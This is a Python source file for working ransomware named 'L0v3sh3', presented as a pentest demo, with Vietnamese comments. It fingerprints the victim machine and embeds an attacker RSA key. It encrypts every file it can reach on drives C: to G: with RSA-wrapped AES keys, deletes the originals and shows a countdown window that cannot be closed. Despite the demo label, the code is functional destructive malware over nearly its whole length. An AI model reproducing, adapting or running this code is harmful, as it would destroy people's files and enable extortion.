import os
import tkinter as tk
from pathlib import Path
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP, AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad
from base64 import b64encode, b64decode
from requests import get
from requests.exceptions import RequestException
from multiprocessing import Pool, cpu_count
from platform import processor, architecture, machine
from platform import system as sys_os
from os import getlogin, system, walk
from os.path import join, expanduser
from uuid import uuid4
from time import time
import json
import base64
from tkinter import messagebox

# =============================================
# CẤU HÌNH & BIẾN TOÀN CỤC
# =============================================

EXCLUDE_EXTENSIONS = {'.py', '.pem', '.exe', '.l0v3sh3', '.dll'}

IGNORE_FILES = ['pathbyter.py',
                'ransompaid.pem',
                'private.pem',
                'donotdelete.json',
                'helloworldgenerator.py',
                'oryourdataislost.json',
                'pathbyter copy.py']

ATKR_PUBLIC_KEY = """MIICIjANBgkqhkiG9w0BAQEFAAOCAg8AMIICCgKCAgEAxOiq056Sy3TAIfxNB8t+
6oE0hYXFWHh3SMeEOKPZs6uoacGEKZqHPyFlym86BLbUGekL5zVQ0idV4rEAl0cy
JnqeqznvGo2FTOQ8kOQeDYbGBhrfvFTZqVmcL6XsYoO3/SEjmIjgEqPU+7obmS2u
JtQAIHyasB7GJO/yNc3jVTumOLNoVw+J3RUY+bHjDd57aw0aP89mw9v+PeRtVeqp
a2viy/CbL2P3PqoR4nCABe42CPBARD6d37aMbQMyrY8A4avGUmLl03E4KG14VGka
ZnWuDVX26mj8f5ZvKzkqRgysL5FSl+6UgT+lput/HCYmce1M18pVL82/tGvN1lyQ
4S51YR3SX+m8X3qYU+6Lgb7el2vKZKcl4MlvIjWQrjGNPfuCAOg+xIaNusYYK/09
FDAekiSh5UYlrSX8O5cwvPcNyD8vzP139KLDt1deCJNOSDhkQTXtbxq84gsWg8tb
fvyyWexPo5sJrohPqwA/Appvcbs1Eczo54KmrxphzKyWz3tonp6y1JWbmg1CORnP
q1Duf44leIFHdiF+9xXYHA3qsiTrhG7sVOf+gw8eqiL00iNQZDt53rOkA2fMb/jS
6lS4Iiq1BBDly/pLPJz/Z26r3kCCzLGj/WlFE4C0mRwlJyan3vHTeJZhZmsHxKgM
YZHPaQzARCJfJqBlUB+WimMCAwEAAQ=="""

DRIVES = ['C:/', 'D:/', 'E:/', 'F:/', 'G:/']

# =============================================
# ICON Ổ KHÓA - Base64 PNG hợp lệ
# =============================================
LOCK_ICON_BASE64 = """
iVBORw0KGgoAAAANSUhEUgAAAEAAAABACAYAAACqaXHeAAAABHNCSVQICAgIfAhkiAAAAAlwSFlz
AAALEwAACxMBAJqcGAAAAvVJREFUeJztm81u00AQx3cmdur0A/UFKHLhUomLkDgXxDkSLZekvXHh
wpF34MSBp0DgAYAEEkg0Py2BwIGDUCJxiBSpIE6cOH0BPkDnHXYtr+M4Xq+9xjsh8ZNGirO73v3P
zM7OehMEAf7jP+rgC6AOoA6gDqAOoA6gDqAOoA6gDqAOoA6gDqAOoA6gDqAOoA6gDqAOoA6gDkAB
YLwA3kAAsAxgPwCA+wBqIDAH8BzAawA/ADgA2B0L4LEvAF4BaJh7HwHokgB3AByNBeDqMAIQT0/H
AviJADgH8ADAHYYA3QUBXIHgLwY9ANsAvkcJ0FUAHJMAAMCqAPiVJICbAM4MwMFYAFc0AM4B3E8a
oOsAXhKAIwAFS4BuDgG4A+CNJUC3CNARAvQJQDc38yMBuAbAAtDNE6ArBKAJYJMRoGMCdIMFYM45
iQWgKwRgB8BbR4BuowC6hXuvSwKwBqAnCtDNCaCbB2CTCUCXANCbOIBuMQCjLgHEMwSgZwJ0zQkT
Z+IAhjkBdAMBmDQButtZA3RzAOiGAIyrAOgWAtB1BaB7A6CbCEBXBkA3C4DuSQB0BQB0MwPolgOg
ywSg6wJA5wLQdQ/QlQHQzQGgywKg+zYLgH4SgC4ZgG52AF02AN0UAPokALrJAHTzA+jKA+jWAKAr
F6BbBkA3R4BuCQBdFQDdkAC6JgB0owB05QHoDgDQpQfQDQagSwqgGwNAd9CACaA7DIAmCYAOAaCb
AUCXHkA3IYAuG3MC6CYC0JUB0JUD0GUB0M0SoCsboJsNQJcGQJcFQDcHgC4JgC4LgK5bAF15AF0S
AF1+AF0eAF0RgK4qgG4oAF1RAN1wALoiAboqALphAHSjAHRlAHTjAHTJAXTjA+jmC9CVA9BNGqAr
C6AbDkA3DoBuXABdGQDdeAG6ZAB0owfoygTopgLQjQGgGwNANwqAblIA3TgAujEAusIAdKMD6MoE
6IoBdOUBdIMAdEUAdNUB1AHUAdQB1AHUAfwF8AfZ0FgbvoMAAAAASUVORK5CYII=
"""


# =============================================
# LỚP: System
# =============================================
class System:
    def __init__(self):
        self.inet_connection = self.__check_inet_connection()
        self.pub_ip = self.__get_public_ip()
        self.os = sys_os()
        self.user = getlogin()
        self.home_dir = expanduser('~')
        self.cpu = processor()
        self.cores = cpu_count()
        self.machine_arch = architecture()[0]
        self.exec_type = architecture()[1]
        self.machine = machine()

    def __check_inet_connection(self):
        try:
            response = system('ping -c 1 8.8.8.8 >nul 2>&1')
            return response == 0
        except:
            return False

    def __get_public_ip(self):
        if self.inet_connection:
            try:
                ip = get('https://api.ipify.org', timeout=3)
                return ip.text
            except:
                pass
        return ''

    def path_crawl(self, path=None, ignore_files=None):
        file_paths = []
        if path is None:
            path = './'
        elif isinstance(path, str) and path.lower() == 'user':
            path = expanduser('~')

        if ignore_files:
            for root, dirs, files in walk(path):
                for f in files:
                    if f not in ignore_files:
                        ext = os.path.splitext(f)[1].lower()
                        if ext not in EXCLUDE_EXTENSIONS:
                            file_paths.append(join(root, f))
        else:
            for root, dirs, files in walk(path):
                for f in files:
                    ext = os.path.splitext(f)[1].lower()
                    if ext not in EXCLUDE_EXTENSIONS:
                        file_paths.append(join(root, f))
        return file_paths

    def gen_id_card(self):
        _id = uuid4()
        idcard = {
            'id': str(_id),
            'pub_ip': self.pub_ip,
            'os': self.os,
            'usr': self.user,
            'machine_arch': self.machine_arch,
            'exec': self.exec_type,
            'timestamp': str(time())
        }
        return str(idcard).encode()


# =============================================
# LỚP: Runtime
# =============================================
class Runtime:
    def __init__(self):
        self.start_time = time()

    def elapsed_time(self):
        elapsed = time() - self.start_time
        print(f'Runtime: {elapsed:.4f} giây\n')


# =============================================
# HÀM MÃ HÓA/GIẢI MÃ
# =============================================

def load_rsa_key(rsa_pubkey):
    key = b64decode(rsa_pubkey)
    return RSA.import_key(key)


def rsa_wrap_aes(rsa_pubkey, aeskey):
    cipher_rsa = PKCS1_OAEP.new(rsa_pubkey)
    cipher_text = cipher_rsa.encrypt(aeskey)
    return b64encode(cipher_text).decode('utf-8')


def rsa_unwrap_aes(rsa_privkey, wrapped_aeskey):
    cipher_rsa = PKCS1_OAEP.new(rsa_privkey)
    return cipher_rsa.decrypt(wrapped_aeskey)


def aescbc_encrypt(rsa_pubkey, data):
    sess_aeskey = get_random_bytes(16)
    rsa_wrapped_aeskey = rsa_wrap_aes(rsa_pubkey, sess_aeskey)
    cipher = AES.new(sess_aeskey, AES.MODE_CBC)
    cipher_text = cipher.encrypt(pad(data, AES.block_size))
    aes_enc_data = b64encode(cipher_text).decode('utf-8')
    iv = b64encode(cipher.iv).decode('utf-8')
    return rsa_wrapped_aeskey, aes_enc_data, iv


def aescbc_decrypt(aeskey, iv, enc_data):
    cipher = AES.new(aeskey, AES.MODE_CBC, iv)
    return unpad(cipher.decrypt(enc_data), AES.block_size)


def aesctr_encrypt(rsa_pubkey, data):
    new_aeskey = get_random_bytes(16)
    rsa_enc_aes_key = rsa_wrap_aes(rsa_pubkey, new_aeskey)
    cipher = AES.new(new_aeskey, AES.MODE_CTR)
    aes_ct = cipher.encrypt(data)
    nonce = b64encode(cipher.nonce).decode('utf-8')
    return rsa_enc_aes_key, aes_ct, nonce


def aesctr_decrypt(aeskey, nonce, enc_data):
    try:
        cipher = AES.new(aeskey, AES.MODE_CTR, nonce=nonce)
        return cipher.decrypt(enc_data)
    except (ValueError, KeyError):
        print('Lỗi giải mã AES-CTR')
        return None


# =============================================
# SỬA: Hàm mã hóa file - nhận DER bytes thay vì object RSA
# =============================================
def encrypt_file_ctr(args):
    """Hàm mã hóa file cho multiprocessing"""
    file_path, sess_pubkey_der = args  # <--- NHẬN DER bytes

    # Import lại key từ DER bên trong worker process
    sess_pubkey = RSA.import_key(sess_pubkey_der)

    try:
        with open(file_path, 'rb') as f:
            data = f.read()
    except (PermissionError, FileNotFoundError) as e:
        print(f'[!] Lỗi đọc {file_path}: {e}')
        return 1

    rsa_enc_aeskey, aes_ct, nonce = aesctr_encrypt(sess_pubkey, data)

    new_kv_entry = {
        'file path': file_path,
        'RSA wrapped AES key': rsa_enc_aeskey,
        'AES CTR nonce': nonce
    }
    with open('oryourdataislost.json', 'a') as f:
        json.dump(new_kv_entry, f)
        f.write('\n')

    encrypted_path = file_path + '.L0v3sh3'
    with open(encrypted_path, 'wb') as f:
        f.write(aes_ct)

    try:
        os.remove(file_path)
    except PermissionError:
        print(f'[!] Không xóa được {file_path} (file đang mở)')
        return 2

    print(f'[+] Đã mã hóa: {file_path}')
    return 0


# =============================================
# KHỞI TẠO TẤN CÔNG
# =============================================

def init_attack(idcard, rsa_pubkey):
    rsa_wrapped_aeskey, aes_enc_idcard, aescbc_iv = aescbc_encrypt(rsa_pubkey, idcard)
    _idcard = {
        'id': {
            'RSA wrapped AES key': rsa_wrapped_aeskey,
            'AES encrypted id card': aes_enc_idcard,
            'AES CBC iv': aescbc_iv
        }
    }
    with open('donotdelete.json', 'w') as f:
        json.dump(_idcard, f)
    with open('oryourdataislost.json', 'w') as f:
        f.write('')
    print('[+] Đã khởi tạo database')


def gen_session_keys(rsa_pubkey):
    keys = RSA.generate(2048)
    sess_privkey = keys.export_key('DER')
    sess_rsa_pubkey = keys.publickey().export_key('DER')

    rsa_wrapped_aeskey, aes_enc_rsa_sess_privkey, aescbc_iv = aescbc_encrypt(rsa_pubkey, sess_privkey)
    stub = {
        'stub': {
            'RSA wrapped AES key': rsa_wrapped_aeskey,
            'AES encrypted session RSA private key': aes_enc_rsa_sess_privkey,
            'AES CBC iv': aescbc_iv
        }
    }
    with open('donotdelete.json', 'r+') as f:
        json_kvdb = json.load(f)
    json_kvdb.update(stub)
    with open('donotdelete.json', 'w') as f:
        json.dump(json_kvdb, f, indent=4)

    return sess_rsa_pubkey


# =============================================
# GIẢI MÃ PHÍA SERVER
# =============================================

def decrypt_idcard():
    atkr_privkey = RSA.import_key(open('private.pem').read())
    with open('donotdelete.json', 'r') as f:
        kvdb = json.load(f)
    rsa_enc_aeskey = b64decode(kvdb['id']['RSA wrapped AES key'])
    aes_enc_idcard = b64decode(kvdb['id']['AES encrypted id card'])
    iv = b64decode(kvdb['id']['AES CBC iv'])
    aeskey = rsa_unwrap_aes(atkr_privkey, rsa_enc_aeskey)
    return aescbc_decrypt(aeskey, iv, aes_enc_idcard).decode()


def decrypt_session_privkey():
    atkr_privkey = RSA.import_key(open('private.pem').read())
    with open('donotdelete.json', 'r') as f:
        data = json.load(f)
    wrapped_aes_key = b64decode(data['stub']['RSA wrapped AES key'])
    aes_enc_sess_privkey = b64decode(data['stub']['AES encrypted session RSA private key'])
    iv = b64decode(data['stub']['AES CBC iv'])
    aeskey = rsa_unwrap_aes(atkr_privkey, wrapped_aes_key)
    session_rsa_private_key = aescbc_decrypt(aeskey, iv, aes_enc_sess_privkey)
    with open('ransompaid.pem', 'wb') as f:
        f.write(session_rsa_private_key)
    print('[+] Đã giải mã session private key -> ransompaid.pem')
    return session_rsa_private_key


def ctrl_z_ransomware(rsa_privkey):
    sess_privkey = RSA.import_key(rsa_privkey)
    kvdb = []
    with open('oryourdataislost.json', 'r') as f:
        for kv_entry in f.readlines():

            kv_entry = kv_entry.strip()
            if kv_entry:
                kvdb.append(json.loads(kv_entry))

    for _file in kvdb:
        enc_file_path_original = _file['file path']
        enc_file_path = enc_file_path_original + '.L0v3sh3'
        wrapped_aeskey = b64decode(_file['RSA wrapped AES key'])
        nonce = b64decode(_file['AES CTR nonce'])
        aeskey = rsa_unwrap_aes(sess_privkey, wrapped_aeskey)

        if os.path.exists(enc_file_path):
            with open(enc_file_path, 'rb') as f:
                enc_data = f.read()
            data = aesctr_decrypt(aeskey, nonce, enc_data)
            if data is not None:
                with open(enc_file_path_original, 'wb') as f:
                    f.write(data)
                os.remove(enc_file_path)
                print(f'[+] Đã giải mã: {enc_file_path_original}')


# =============================================
# GUI COUNTDOWN - CÓ HÌNH Ổ KHÓA
# =============================================

def start_countdown_gui():
    """GUI Tkinter có hình ổ khóa và đếm ngược"""

    def countdown(count_str):
        parts = count_str.split(':')
        if len(parts) == 4:
            day, hour, minute, second = map(int, parts)
        else:
            day = 0
            hour, minute, second = map(int, parts)

        if day > 0:
            label.config(text=f'{day:02d}d {hour:02d}:{minute:02d}:{second:02d}')
        else:
            label.config(text=f'{hour:02d}:{minute:02d}:{second:02d}')

        if day > 0 or hour > 0 or minute > 0 or second > 0:
            if second > 0:
                second -= 1
            elif minute > 0:
                minute -= 1
                second = 59
            elif hour > 0:
                hour -= 1
                minute = 59
                second = 59
            elif day > 0:
                day -= 1
                hour = 23
                minute = 59
                second = 59
            root.after(1000, countdown, f"{day}:{hour}:{minute}:{second}")

    def disable_close():
        pass

    root = tk.Tk()
    root.title('L0v3sh3 Ransomware')
    root.geometry('580x460')
    root.resizable(False, False)
    root.configure(bg='#1e1e1e')
    root.attributes('-topmost', True)
    root.protocol("WM_DELETE_WINDOW", disable_close)

    # ---------- TẠO ẢNH Ổ KHÓA TỪ BASE64 ----------
    lock_image = None
    try:
        icon_data = base64.b64decode(LOCK_ICON_BASE64.strip())

        # Lưu tạm ra file temp
        temp_icon_path = os.path.join(os.environ.get('TEMP', '/tmp'), 'lock_icon.png')
        with open(temp_icon_path, 'wb') as f:
            f.write(icon_data)

        # Dùng PhotoImage với file
        lock_image = tk.PhotoImage(file=temp_icon_path)
        lock_image = lock_image.zoom(4, 4)  # Phóng to 64x64
    except Exception as e:
        print(f'[!] Lỗi tạo ảnh: {e}')
        lock_image = None

    # ---------- FRAME TRÊN: ẢNH + CHỮ ----------
    top_frame = tk.Frame(root, bg='#1e1e1e')
    top_frame.pack(pady=20)

    if lock_image:
        img_label = tk.Label(top_frame, image=lock_image, bg='#1e1e1e')
        img_label.image = lock_image
        img_label.pack(side=tk.LEFT, padx=20)
    else:
        fallback_label = tk.Label(
            top_frame, text='🔒', font=('Segoe UI', 48),
            fg='#ff3333', bg='#1e1e1e'
        )
        fallback_label.pack(side=tk.LEFT, padx=20)

    info_text = tk.Label(
        top_frame,
        text="Your files have been encrypted!\n\n"
             "This is a penetration testing demo.\n"
             "However, your data may still be at risk if you run it on real files.",
        font=('Consolas', 13, 'bold'),
        fg='#ff4444', bg='#1e1e1e', justify=tk.LEFT
    )
    info_text.pack(side=tk.LEFT, padx=10)

    # ---------- LABEL ĐẾM NGƯỢC ----------
    global label
    label = tk.Label(
        root,
        font=('Consolas', 38, 'bold'),
        fg='#00ff00', bg='#222222',
        width=16, height=1
    )
    label.pack(pady=20)

    # ---------- NÚT BẤM ----------
    def action_click():
        messagebox.showinfo(
            "Thông báo",
            "Đây là bản demo pentest hợp pháp.\n"
            "dữ liệu của bạn có thể gặp nguy hiểm"
        )

    btn = tk.Button(
        root, text="🔓 Decrypt / Hướng dẫn giải mã",
        font=('Consolas', 13, 'bold'),
        fg='#ffffff', bg='#cc3333',
        activebackground='#992222',
        activeforeground='#ffffff',
        command=action_click, width=30, height=2,
        relief=tk.RAISED, bd=3
    )
    btn.pack(pady=20)

    # ---------- FOOTER ----------
    footer = tk.Label(
        root,
        text="Contact: your-security-team@company.com",
        font=('Consolas', 9), fg='#888888', bg='#1e1e1e'
    )
    footer.pack(side=tk.BOTTOM, pady=10)

    countdown('5:00:00:00')
    root.mainloop()


# =============================================
# LUỒNG CHÍNH
# =============================================
if __name__ == '__main__':
    print("=" * 60)
    print("  L0v3sh3 Ransomware - Pentest Demo (Có hình ổ khóa)")
    print("=" * 60)

    runtime = Runtime()

    # Bước 1: Thu thập thông tin
    victim_system = System()
    victim_id = victim_system.gen_id_card()
    print(f'[*] Victim ID generated')

    # Bước 2: Load public key + khởi tạo
    atkr_pubkey = load_rsa_key(ATKR_PUBLIC_KEY)
    init_attack(victim_id, atkr_pubkey)

    # Bước 3: Tạo session keys
    sess_rsa_pubkey = gen_session_keys(atkr_pubkey)
    sess_pubkey = RSA.import_key(sess_rsa_pubkey)

    # ===== SỬA: Export key thành DER bytes để pickle được =====
    sess_pubkey_der = sess_pubkey.export_key('DER')

    # Bước 4: Quét và mã hóa
    target_dirs = [d for d in DRIVES if os.path.exists(d)]

    if target_dirs:
        for target_dir in target_dirs:
            print(f'\n[*] Đang quét: {target_dir}')
            target_files = victim_system.path_crawl(target_dir, IGNORE_FILES)
            print(f'[*] Tìm thấy {len(target_files)} file mục tiêu')

            if target_files:
                # SỬA: Gửi DER bytes thay vì object RSA
                args_list = [(f, sess_pubkey_der) for f in target_files]
                with Pool(victim_system.cores) as pool:
                    pool.map(encrypt_file_ctr, args_list)
                print(f'[+] Hoàn thành mã hóa {target_dir}')
    else:
        print('[*] Không tìm thấy ổ E:/. Quét thư mục hiện tại...')
        target_files = victim_system.path_crawl('./', IGNORE_FILES)
        if target_files:
            # SỬA: Gửi DER bytes thay vì object RSA
            args_list = [(f, sess_pubkey_der) for f in target_files]
            with Pool(victim_system.cores) as pool:
                pool.map(encrypt_file_ctr, args_list)
            print(f'[+] Hoàn thành mã hóa thư mục hiện tại')

    runtime.elapsed_time()
    print('\n[*] Khởi chạy GUI đếm ngược...')

    if os.path.exists('private.pem'):
        try:
            idcard = decrypt_idcard()
            print(f'[*] ID Card: {eval(idcard)}')
            decrypt_session_privkey()
        except Exception as e:
            print(f'[!] Server-side: {e}')

    start_countdown_gui()